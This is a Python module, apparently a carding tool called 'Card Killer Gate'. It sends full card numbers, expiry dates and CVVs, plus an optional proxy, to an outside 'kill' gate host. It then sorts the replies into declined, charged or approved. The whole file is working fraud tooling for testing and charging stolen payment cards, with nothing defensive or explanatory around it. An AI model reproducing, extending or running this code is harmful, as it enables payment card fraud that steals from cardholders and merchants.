# card_killer.py — Card Killer Gate (killer-gate-production.up.railway.app)
import asyncio
import json
import urllib.parse

import aiohttp

API_BASE = "http://killer-gate-production.up.railway.app/kill"


async def _get(url, timeout=90):
    async with aiohttp.ClientSession() as s:
        async with s.get(url, ssl=False, timeout=timeout) as r:
            return await r.text()


def _classify(text):
    up = (text or "").upper()
    if any(k in up for k in ("DECLINED", "DECLINE", "NOT APPROVED", "FAILED", "DO NOT HONOR", "INSUFFICIENT_FUNDS", "INVALID_CARD")):
        return "declined"
    if any(k in up for k in ("CHARGED", "ORDER_PAID", "ORDER_PLACED", "SUCCESS", "THANK", "PAID")):
        return "charged"
    if any(k in up for k in ("APPROVED", "INSUFFICIENT", "CVV", "3DS", "AUTHENTICATION", "OTP", "CVV2")):
        return "approved"
    return "declined"


async def check(card, proxy="", amount=10):
    """
    card: '4111111111111111|01|25|123'
    proxy: optional, appended if provided
    amount: default 10 (USD)
    returns dict: {outcome, message, card, amount, raw_response}
    """
    encoded_cc = urllib.parse.quote(card, safe="|")
    url = f"{API_BASE}?cc={encoded_cc}&amount={amount}"
    if proxy:
        url += f"&proxy={urllib.parse.quote(proxy, safe='')}"

    try:
        text = await _get(url)
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:120], "card": card,
                "amount": f"{amount}$", "raw_response": {"error": str(e)[:200]}}

    data = None
    try:
        data = json.loads(text)
    except Exception:
        data = None

    if isinstance(data, dict):
        msg = str(
            data.get("message")
            or data.get("response")
            or data.get("status")
            or data.get("result")
            or data.get("error")
            or ""
        ).strip()
        status_raw = str(data.get("status") or data.get("result") or "").upper()
        amt = str(data.get("amount") or data.get("price") or "").strip()
    else:
        msg = (text or "").strip()[:300]
        status_raw = ""
        amt = ""

    if not amt:
        amt = f"{amount}$"

    outcome = _classify(status_raw + " " + msg + " " + (text or ""))

    return {
        "outcome": outcome,
        "message": msg or status_raw or "No response",
        "card": card,
        "amount": amt if amt.endswith("$") else f"{amt}$",
        "raw_response": data if data is not None else {"raw": text[:800]},
    }